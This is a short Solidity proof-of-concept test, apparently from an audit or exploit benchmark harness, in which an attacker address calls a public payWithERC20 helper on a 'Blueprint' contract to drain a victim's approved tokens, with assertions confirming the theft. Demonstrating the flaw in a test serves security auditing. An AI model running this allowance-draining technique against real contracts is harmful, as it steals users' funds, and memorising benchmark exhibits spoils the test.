// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9119_L04_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _victim(victim);
        _attacker(attacker);
        _measureToken(address(mockToken));

        // Victim holds tokens and approves Blueprint (normal setup for createAgentWithToken).
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker abuses the public payWithERC20 helper to pull the victim's tokens.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 1000e18, "attacker did not steal victim tokens");
        assertEq(mockToken.balanceOf(victim), 0, "victim still holds tokens");
    }
}
